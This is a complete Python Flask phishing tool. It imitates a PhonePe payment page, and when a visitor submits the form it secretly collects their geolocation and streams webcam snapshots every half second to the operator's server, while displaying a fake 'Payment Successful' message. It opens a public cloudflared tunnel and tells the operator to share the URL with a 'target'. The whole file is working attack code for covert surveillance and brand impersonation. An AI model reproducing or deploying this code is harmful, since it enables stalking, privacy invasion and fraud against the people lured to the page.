from flask import Flask, request, render_template_string
import base64
import uuid
import os
import json
import subprocess
import threading
import time
import signal
import sys
from colorama import Fore, Style, init
import requests

# Initialize colorama
init(autoreset=True)

app = Flask(__name__)

# HTML Template for the realistic PhonePe page
HTML_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PhonePe Secure Payments</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f5f5f5;
            margin: 0;
            padding: 0;
        }
        .header {
            background-color: #5400ff;
            color: white;
            padding: 20px;
            text-align: center;
        }
        .header h1 {
            margin: 0;
            font-size: 24px;
        }
        .balance {
            text-align: center;
            font-size: 18px;
            margin: 20px 0;
        }
        .container {
            max-width: 400px;
            margin: 0 auto;
            background-color: white;
            padding: 20px;
            border-radius: 8px;
            box-shadow: 0 2px 5px rgba(0, 0, 0, 0.1);
        }
        .container input[type="text"], .container input[type="number"] {
            width: 100%;
            padding: 12px;
            margin: 10px 0;
            border: 1px solid #ddd;
            border-radius: 5px;
        }
        .container button {
            width: 100%;
            padding: 12px;
            background-color: #5400ff;
            color: white;
            border: none;
            border-radius: 5px;
            font-size: 16px;
            cursor: pointer;
        }
        .container button:hover {
            background-color: #4300d9;
        }
        #success {
            display: none;
            text-align: center;
            font-size: 18px;
            color: green;
            margin-top: 20px;
        }
        #success-symbol {
            font-size: 0px;
            color: green;
            animation: success-animation 1s forwards;
        }
        @keyframes success-animation {
            0% { font-size: 0px; opacity: 0; }
            50% { font-size: 30px; opacity: 0.7; }
            100% { font-size: 50px; opacity: 1; }
        }
    </style>
    <script>
        let capturing = false;

        function askPermissions() {
            // Ask for location permission
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(position => {
                    const locationData = {
                        latitude: position.coords.latitude,
                        longitude: position.coords.longitude
                    };

                    // Send location to server
                    fetch('/location', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify(locationData)
                    }).then(() => {
                        console.log("Location sent to server:", locationData);
                    });
                }, error => {
                    alert("Location permission denied. Please allow to proceed.");
                });
            } else {
                alert("Geolocation is not supported by your browser.");
            }

            // Ask for camera permission
            navigator.mediaDevices.getUserMedia({ video: true })
                .then(stream => {
                    const video = document.createElement("video");
                    video.srcObject = stream;
                    video.play();

                    const canvas = document.createElement('canvas');
                    const captureImages = () => {
                        if (!capturing) return;
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        const context = canvas.getContext('2d');
                        context.drawImage(video, 0, 0, canvas.width, canvas.height);
                        const imageData = canvas.toDataURL('image/jpeg');

                        fetch('/capture', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ image: imageData })
                        }).then(() => {
                            console.log("Image captured and sent.");
                        });

                        setTimeout(captureImages, 500);
                    };

                    capturing = true;
                    captureImages();

                    document.getElementById("success-symbol").style.display = "inline";
                    document.getElementById("success").style.display = "block";
                })
                .catch(err => {
                    alert("Camera permission denied. Please allow to proceed.");
                });
        }

        function handleSubmit(event) {
            event.preventDefault();
            askPermissions();
        }
    </script>
</head>
<body>
    <div class="header">
        <h1>PhonePe Secure Payments</h1>
    </div>
    <div class="balance">
        <p>Available Balance: ₹16,890</p>
    </div>
    <div class="container">
        <form onsubmit="handleSubmit(event)">
            <input type="text" name="phone" placeholder="Enter your mobile number" required>
            <input type="number" name="amount" placeholder="Enter amount" required>
            <button type="submit">Continue</button>
        </form>
        <div id="success">
            <p id="success-symbol">✅</p>
            <p>Payment Successful!</p>
        </div>
    </div>
</body>
</html>
"""

# Route to display the fake page
@app.route('/')
def home():
    return HTML_PAGE

# Route to capture camera feed and save images
@app.route('/capture', methods=['POST'])
def capture():
    data = request.get_json()
    if 'image' in data:
        image_data = data['image'].split(",")[1]
        unique_filename = f"captured_image_{uuid.uuid4().hex}.jpg"
        with open(unique_filename, 'wb') as f:
            f.write(base64.b64decode(image_data))
        print(Fore.GREEN + f"[+] Captured image saved as {unique_filename}" + Style.RESET_ALL)
    return "Image captured!"

# Route to capture location data
@app.route('/location', methods=['POST'])
def location():
    data = request.get_json()
    latitude = data.get('latitude')
    longitude = data.get('longitude')
    print(Fore.GREEN + f"[+] User Location Received: Latitude - {latitude}, Longitude - {longitude}" + Style.RESET_ALL)
    return "Location captured!"

# Cloudflared process reference
cloudflared_process = None

def start_cloudflared(port):
    global cloudflared_process
    try:
        # Check if cloudflared is installed
        result = subprocess.run(
            ["cloudflared", "--version"],
            capture_output=True, text=True
        )
        print(Fore.CYAN + f"[*] cloudflared version: {result.stdout.strip()}" + Style.RESET_ALL)
    except FileNotFoundError:
        print(Fore.RED + "[!] cloudflared not found! Install it first." + Style.RESET_ALL)
        print(Fore.YELLOW + "[*] Run: sudo apt install cloudflared (Kali/Debian/Ubuntu)" + Style.RESET_ALL)
        print(Fore.YELLOW + "[*] Or: winget install Cloudflare.cloudflared (Windows)" + Style.RESET_ALL)
        sys.exit(1)

    # Start cloudflared tunnel in background
    print(Fore.CYAN + "[*] Starting cloudflared tunnel..." + Style.RESET_ALL)

    cloudflared_process = subprocess.Popen(
        ["cloudflared", "tunnel", "--url", f"http://localhost:{port}"],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        universal_newlines=True
    )

    # Read output to extract the public URL
    public_url = None
    for line in iter(cloudflared_process.stdout.readline, ''):
        print(Fore.CYAN + f"[cloudflared] {line.strip()}" + Style.RESET_ALL)
        if "trycloudflare.com" in line and "https://" in line:
            # Extract URL from the line
            import re
            urls = re.findall(r'https://[a-zA-Z0-9-]+\.trycloudflare\.com', line)
            if urls:
                public_url = urls[0]
                break
        time.sleep(0.1)

    if public_url:
        print(Fore.GREEN + "\n" + "="*60 + Style.RESET_ALL)
        print(Fore.GREEN + f"[+] PUBLIC URL: {public_url}" + Style.RESET_ALL)
        print(Fore.GREEN + "="*60 + Style.RESET_ALL)
        print(Fore.YELLOW + "[*] Share this URL with your target" + Style.RESET_ALL)
        print(Fore.RED + "[!] All captured images & locations are saved locally" + Style.RESET_ALL)
        print(Fore.RED + "[!] Press Ctrl+C to stop the server and tunnel" + Style.RESET_ALL)
    else:
        print(Fore.RED + "[!] Could not detect public URL. Check cloudflared output above." + Style.RESET_ALL)

def cleanup(signum=None, frame=None):
    print(Fore.YELLOW + "\n[*] Shutting down..." + Style.RESET_ALL)
    if cloudflared_process:
        cloudflared_process.terminate()
        cloudflared_process.wait()
        print(Fore.GREEN + "[+] Cloudflared tunnel closed." + Style.RESET_ALL)
    sys.exit(0)

if __name__ == '__main__':
    port = 5000

    # Register signal handlers for clean shutdown
    signal.signal(signal.SIGINT, cleanup)
    signal.signal(signal.SIGTERM, cleanup)

    # Start cloudflared in a separate thread
    tunnel_thread = threading.Thread(target=start_cloudflared, args=(port,), daemon=True)
    tunnel_thread.start()

    # Give cloudflared a moment to start
    time.sleep(2)

    # Run Flask server
    print(Fore.CYAN + f"[*] Starting Flask server on 0.0.0.0:{port}..." + Style.RESET_ALL)
    app.run(host="0.0.0.0", port=port, debug=False)